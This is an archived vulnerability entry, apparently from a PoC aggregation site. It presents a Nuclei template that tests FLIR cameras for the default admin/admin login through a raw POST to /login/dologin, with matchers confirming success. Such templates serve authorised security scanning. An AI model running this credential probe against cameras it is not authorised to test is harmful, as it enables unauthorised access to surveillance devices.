---
title: 'flir-default-login: Flir Default Login'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Flir Default Login
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/flir/flir-default-login.yaml
biupoc_url: https://poc.biu.life/ti/8nX5oqV6aE0RZfNoOxhH6JmhS-9Rhfs8SrMDcih1vBTBzMc3qBF1dtgaglkxY1-BRy3bJmTV
references:
- https://www.videoexpertsgroup.com/glossary/flir-default-ip-username-password
- https://www.eevblog.com/forum/thermal-imaging/flir-password-list/
- https://flir.custhelp.com/app/answers/detail/a_id/3638/~/flir---a50%2Fa70-and-flir-a400%2Fa500%2F-a700-default-login-credentials
- https://www.flir.com/support-center/instruments2/how-do-i-reset-my-fc-r-camera-to-factory-default-settings/
- https://flir.custhelp.com/app/answers/detail/a_id/2992/~/flir---ax8-new-user-guide
- https://www.flir.com/support-center/instruments2/web-interface-exercise/
- https://www.psicompany.com/man-prod-info/FLIR/Building-Security/IP-Series/FLIR-IP-WEB-INTERFACE-FAQ.pdf
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/flir-default-login.yaml
- https://movitherm.com/support/how-to-login-to-the-flir-camera-interface-for-a50-a70-a400-a700-cameras/
- https://smartvision.dev/vms-software/how-to-connect-to-flir-ip-cameras.htm
---

# flir-default-login: Flir Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/8nX5oqV6aE0RZfNoOxhH6JmhS-9Rhfs8SrMDcih1vBTBzMc3qBF1dtgaglkxY1-BRy3bJmTV) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Flir Default Login
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Flir default login credentials (admin/admin) were discovered.

## PoC

```yaml
id: flir-default-login

info:
  name: Flir Default Login
  author: pikpikcu
  severity: medium
  description: Flir default login credentials (admin/admin) were discovered.
  reference:
    - https://securitycamcenter.com/flir-default-password/
  classification:
    cwe-id: CWE-798
  metadata:
    max-request: 1
  tags: default-login,flir,camera,iot,vuln

http:
  - raw:
      - |
        POST /login/dologin HTTP/1.1
        Host: {{Hostname}}
        Accept: */*
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8

        user_name={{username}}&user_password={{password}}

    payloads:
      username:
        - admin
      password:
        - admin
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: word
        words:
          - '"success"'

      - type: dsl
        dsl:
          - contains(tolower(header), 'text/html')
          - contains(tolower(header), 'phpsessid')
          - contains(tolower(header), 'showcameraid')
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100afddbcb27d64395a954c03b95547f6b80519581633181cee9faf68d2dab5292002210085a4aef1add8c341e6f48327fc140dd7eff66496b79f99490136fbadd17c36e6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_flir-default-login-flir-default-login.yaml`](../../pocs/2025/2025_flir-default-login-flir-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/flir/flir-default-login.yaml
- https://www.videoexpertsgroup.com/glossary/flir-default-ip-username-password
- https://www.eevblog.com/forum/thermal-imaging/flir-password-list/
- https://flir.custhelp.com/app/answers/detail/a_id/3638/~/flir---a50%2Fa70-and-flir-a400%2Fa500%2F-a700-default-login-credentials
- https://www.flir.com/support-center/instruments2/how-do-i-reset-my-fc-r-camera-to-factory-default-settings/
- https://flir.custhelp.com/app/answers/detail/a_id/2992/~/flir---ax8-new-user-guide
- https://www.flir.com/support-center/instruments2/web-interface-exercise/
- https://www.psicompany.com/man-prod-info/FLIR/Building-Security/IP-Series/FLIR-IP-WEB-INTERFACE-FAQ.pdf
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/flir-default-login.yaml
- https://movitherm.com/support/how-to-login-to-the-flir-camera-interface-for-a50-a70-a400-a700-cameras/
- https://smartvision.dev/vms-software/how-to-connect-to-flir-ip-cameras.htm
